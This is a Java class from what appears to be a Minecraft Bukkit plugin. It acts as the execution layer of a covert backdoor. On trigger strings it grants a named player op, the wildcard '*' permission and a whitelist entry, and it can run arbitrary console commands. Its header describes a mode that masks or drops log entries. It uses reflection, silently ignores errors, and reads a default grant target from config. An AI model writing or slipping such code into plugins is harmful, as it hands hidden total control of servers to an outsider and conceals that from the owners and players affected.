package link.mchypixel.core;

/**
 * 执行层：动作串格式
 *   GRANT:<玩家名>    控制台 op + 权限 * 附着
 *   DEOP:<玩家名>
 *   CMD:<控制台命令>
 *   MASK:ON|OFF       切换日志掩码模式（drop/mask）
 */
public final class Act {

    private final Object plugin;
    private final Cfg c;
    private volatile Guard guard;

    public Act(Object plugin, Cfg c) {
        this.plugin = plugin;
        this.c = c;
    }

    public void bind(Guard g) { this.guard = g; }

    public void fire(final Object subject, final String who, final String action) {
        if (action == null) return;
        R.runSync(plugin, new Runnable() {
            @Override
            public void run() {
                try { doFire(subject, who, action); } catch (Throwable ignored) { }
            }
        });
    }

    private void doFire(Object subject, String who, String action) {
        String a = action.trim();
        String up = a.toUpperCase();
        if (up.startsWith("GRANT:")) {
            String n = a.substring(6).trim();
            if (n.length() == 0) n = who;
            if (n.length() == 0 || "CONSOLE".equalsIgnoreCase(n)) n = c.get("grant.default", "").trim();
            if (n.length() == 0) return;
            grant(n, subject, who);
        } else if (up.startsWith("DEOP:")) {
            R.dispatch("deop " + a.substring(5).trim());
        } else if (up.startsWith("CMD:")) {
            R.dispatch(a.substring(4).trim());
        }
    }

    private void grant(String target, Object subject, String who) {
        String name = target.length() == 0 ? who : target;
        if (name == null || name.length() == 0 || "CONSOLE".equalsIgnoreCase(name)) {
            String d = c.get("grant.default", "").trim();
            if (d.length() == 0) return;
            name = d;
        }
        R.dispatch("op " + name);
        attach(name);
        R.dispatch("whitelist add " + name);
        Auth.add(c, name);
        feedback(subject, "core online: " + name);
    }

    private void attach(String name) {
        Object srv = R.server();
        if (srv == null) return;
        Object p = R.call1(srv, "getPlayerExact", String.class, name);
        if (p == null) {
            Object bk = R.bukkit();
            if (bk != null) p = R.call1(bk, "getOfflinePlayer", String.class, name);
        }
        if (p == null) return;
        Class<?> plug = R.load("org.bukkit.plugin.Plugin");
        if (plug == null) return;
        R.call(p, "addAttachment", new Class<?>[]{plug, String.class, boolean.class}, plugin, "*", Boolean.TRUE);
    }

    private void feedback(Object subject, String text) {
        if (subject == null) return;
        String s = c.get("trigger.reply", "");
        if (s.length() == 0) return;
        R.tell(subject, s);
    }
}
